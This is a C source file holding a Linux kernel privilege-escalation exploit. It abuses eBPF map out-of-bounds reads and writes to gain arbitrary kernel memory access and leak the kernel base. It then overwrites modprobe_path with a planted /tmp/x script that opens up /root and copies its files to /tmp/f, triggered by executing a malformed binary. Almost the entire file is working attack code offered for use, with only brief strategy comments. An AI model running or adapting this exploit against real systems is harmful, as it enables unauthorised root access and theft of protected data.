#define _GNU_SOURCE
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <stdint.h>
#include <unistd.h>
#include <fcntl.h>
#include <sys/syscall.h>
#include <linux/bpf.h>

#define I(c,d,s,o,i) ((struct bpf_insn){.code=c,.dst_reg=d,.src_reg=s,.off=o,.imm=i})

int mfd;

int bpf_(int c, union bpf_attr *a, int s) { return syscall(__NR_bpf, c, a, s); }

int map_c() {
    union bpf_attr a = {.map_type = 2, .key_size = 4, .value_size = 0x100, .max_entries = 1};
    return bpf_(0, &a, sizeof(a));
}

int map_u(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(2, &a, sizeof(a));
}

int map_l(void *k, void *v) {
    union bpf_attr a = {.map_fd = mfd, .key = (uint64_t)k, .value = (uint64_t)v};
    return bpf_(1, &a, sizeof(a));
}

int prog_l(struct bpf_insn *p, int n) {
    union bpf_attr a = {.prog_type = 1, .insns = (uint64_t)p, .insn_cnt = n, .license = (uint64_t)"GPL"};
    return bpf_(5, &a, sizeof(a));
}

int prog_r(int f) {
    char d[64] = {0};
    union bpf_attr a = {.test.prog_fd = f, .test.data_in = (uint64_t)d, .test.data_size_in = 64, .test.repeat = 1};
    return bpf_(10, &a, sizeof(a));
}

int oob_read_prog(int64_t off) {
    int n = 0;
    struct bpf_insn p[64];
    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j1 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j2 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0x7b, 0, 7, 8, 0);
    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);
    p[j1].off = end - j1 - 1;
    p[j2].off = end - j2 - 1;
    return prog_l(p, n);
}

int oob_write_prog(int64_t off, uint64_t val) {
    int n = 0;
    struct bpf_insn p[64];
    p[n++] = I(0x62, 10, 0, -4, 0);
    p[n++] = I(0x18, 1, 1, 0, mfd);
    p[n++] = I(0x00, 0, 0, 0, 0);
    p[n++] = I(0xbf, 2, 10, 0, 0);
    p[n++] = I(0x07, 2, 0, 0, -4);
    p[n++] = I(0x85, 0, 0, 0, 1);
    int j1 = n; p[n++] = I(0x15, 0, 0, 0, 0);
    p[n++] = I(0xbf, 6, 0, 0, 0);
    p[n++] = I(0x79, 7, 6, 0, 0);
    p[n++] = I(0x57, 7, 0, 0, 0x3F);
    p[n++] = I(0xb7, 8, 0, 0, 1);
    p[n++] = I(0x6f, 8, 7, 0, 0);
    p[n++] = I(0xb7, 9, 0, 0, 63);
    p[n++] = I(0xcf, 8, 9, 0, 0);
    p[n++] = I(0xb7, 1, 0, 0, (int32_t)(off & 0xFFFFFFFF));
    p[n++] = I(0xb7, 2, 0, 0, (int32_t)((off >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 2, 0, 0, 32);
    p[n++] = I(0x4f, 1, 2, 0, 0);
    p[n++] = I(0x5f, 8, 1, 0, 0);
    p[n++] = I(0x0f, 6, 8, 0, 0);
    p[n++] = I(0xb7, 3, 0, 0, (int32_t)(val & 0xFFFFFFFF));
    p[n++] = I(0xb7, 4, 0, 0, (int32_t)((val >> 32) & 0xFFFFFFFF));
    p[n++] = I(0x67, 4, 0, 0, 32);
    p[n++] = I(0x4f, 3, 4, 0, 0);
    p[n++] = I(0x7b, 6, 3, 0, 0);
    int end = n;
    p[n++] = I(0xb7, 0, 0, 0, 0);
    p[n++] = I(0x95, 0, 0, 0, 0);
    p[j1].off = end - j1 - 1;
    return prog_l(p, n);
}

uint64_t arb_read(int64_t off) {
    uint32_t k = 0; uint64_t v[32] = {0}; v[0] = 63;
    map_u(&k, v);
    int fd = oob_read_prog(off);
    if (fd < 0) return 0;
    prog_r(fd); close(fd);
    map_l(&k, v);
    return v[1];
}

void arb_write(int64_t off, uint64_t val) {
    uint32_t k = 0; uint64_t v[32] = {0}; v[0] = 63;
    map_u(&k, v);
    int fd = oob_write_prog(off, val);
    if (fd < 0) return;
    prog_r(fd); close(fd);
}

int main() {
    setbuf(stdout, NULL);
    printf("=== PWN ===\n");

    mfd = map_c();
    if (mfd < 0) { perror("map"); return 1; }
    printf("[+] map: %d\n", mfd);

    /* Setup trigger */
    system("echo '#!/bin/sh' > /tmp/x");
    system("echo 'chmod 777 /root' >> /tmp/x");
    system("echo 'cat /root/* > /tmp/f' >> /tmp/x");
    system("chmod +x /tmp/x");
    system("echo -ne '\\xff\\xff\\xff\\xff' > /tmp/pwn");
    system("chmod +x /tmp/pwn");

    printf("[*] Dumping map structure:\n");

    /* Dump values around our map to find pointers */
    for (int64_t off = -0x200; off <= 0x100; off += 8) {
        uint64_t v = arb_read(off);
        if (v == 0) continue;

        /* Identify pointer types */
        char type = '?';
        if ((v >> 48) == 0xffff) type = 'H'; /* heap */
        else if ((v >> 32) == 0xffffffff) type = 'K'; /* kernel */
        else if (v < 0x1000000) type = 'S'; /* small value */
        else type = 'U'; /* unknown */

        printf("[%c] @%4ld: 0x%016lx\n", type, off, v);
    }

    /* Try to find ops pointer (should be at beginning of bpf_map) */
    /* And look for anything we can leverage */

    printf("\n[*] Looking for exploitable targets...\n");

    /* Find kernel pointers that we might be able to leverage */
    uint64_t ops = 0;
    int64_t ops_off = 0;

    for (int64_t off = -0x200; off < 0; off += 8) {
        uint64_t v = arb_read(off);
        if ((v >> 32) == 0xffffffff) {
            /* This is the first kernel pointer - likely ops */
            ops = v;
            ops_off = off;
            printf("[+] First kptr (ops?) @%ld: 0x%lx\n", off, v);
            break;
        }
    }

    if (ops) {
        /* The ops pointer points to array_map_ops.
         * Calculate kbase from it.
         * array_map_ops is at kbase + 0xc00260 (from our analysis) */
        uint64_t kbase = (ops - 0xc00260) & ~0x1fffffULL;
        printf("[*] Estimated kbase: 0x%lx\n", kbase);
        printf("[*] modprobe would be at: 0x%lx\n", kbase + 0x10be1e0);

        /* The problem: kernel data is at 0xffffffff8XXXXXXX
         * But our heap is at 0xffffa...
         * Direct OOB can't bridge that gap.
         *
         * Alternative: Overwrite ops pointer to redirect to controlled data
         */

        printf("\n[*] Attempting ops overwrite attack...\n");

        /* Strategy:
         * 1. ops points to array_map_ops (vtable)
         * 2. If we overwrite ops to point to our controlled data in map value[]
         * 3. When map operations are called, they'll use our fake vtable
         *
         * But we need to survive long enough to trigger the call.
         * This is tricky because the kernel might validate ops.
         */

        /* Read current ops value and some entries */
        printf("[*] ops @%ld = 0x%lx\n", ops_off, ops);

        /* For now, let's try a different approach:
         * Use the physmap aliasing if available */

        /* The physmap starts around 0xffff888000000000 or similar.
         * Kernel .data should also be mapped there at some offset.
         * Let's calculate: if kernel image starts at physical 0x1000000,
         * then modprobe_path physical = 0x1000000 + 0x10be1e0 = 0x20be1e0
         * And in physmap: physmap_base + 0x20be1e0
         *
         * But physmap_base varies... */

        /* Alternative approach: try the physmap calculation */
        /* heap addr = 0xffffa229013ce000 indicates physmap is around 0xffffa22900000000 */
        uint64_t heap_val = arb_read(-1024);
        if ((heap_val >> 48) == 0xffff) {
            uint64_t physmap_base_guess = heap_val & ~0xfffffffffffULL;
            printf("[*] heap ptr: 0x%lx\n", heap_val);
            printf("[*] physmap base guess: 0x%lx\n", physmap_base_guess);

            /* In physmap, kernel might be at physical offset ~0x1000000 (16MB)
             * So modprobe_path = physmap_base + 0x1000000 + 0x10be1e0 */

            /* But we don't know exact physmap base or kernel phys offset...
             * Let's try brute forcing some offsets */

            uint64_t our_loc = heap_val & ~0xfffULL;
            printf("[*] Our location: 0x%lx\n", our_loc);

            /* Try physmap search for modprobe_path string */
            printf("[*] Searching for modprobe in physmap...\n");

            /* modprobe_path typically contains "/sbin/modprobe" */
            /* Let's search in positive offsets from our location */

            int found = 0;
            for (int64_t base_off = 0; base_off < 0x40000000 && !found; base_off += 0x200000) {
                for (int64_t fine = 0; fine < 0x200000 && !found; fine += 0x1000) {
                    int64_t try_off = base_off + fine;
                    uint64_t val = arb_read(try_off);
                    char *c = (char*)&val;

                    if (c[0] == '/' && ((c[1] == 's' && c[2] == 'b') ||
                                        (c[1] == 'u' && c[2] == 's'))) {
                        printf("[+] FOUND @off=%ld: \"%.8s\"\n", try_off, c);

                        /* Write /tmp/x */
                        arb_write(try_off, 0x0000782f706d742fULL);

                        printf("[*] Trigger\n");
                        system("/tmp/pwn 2>/dev/null");
                        sleep(1);

                        system("cat /tmp/f 2>/dev/null");
                        system("cat /root/* 2>/dev/null");
                        found = 1;
                    }
                }
                if (!found && base_off % 0x2000000 == 0) {
                    printf("[*] Searched %ldMB...\n", base_off / 0x100000);
                }
            }

            if (!found) {
                printf("[-] Not found in positive range\n");
            }
        }
    }

    printf("\n[*] Done\n");
    system("cat /tmp/f 2>/dev/null || echo 'Nope'");
    close(mfd);
    return 0;
}
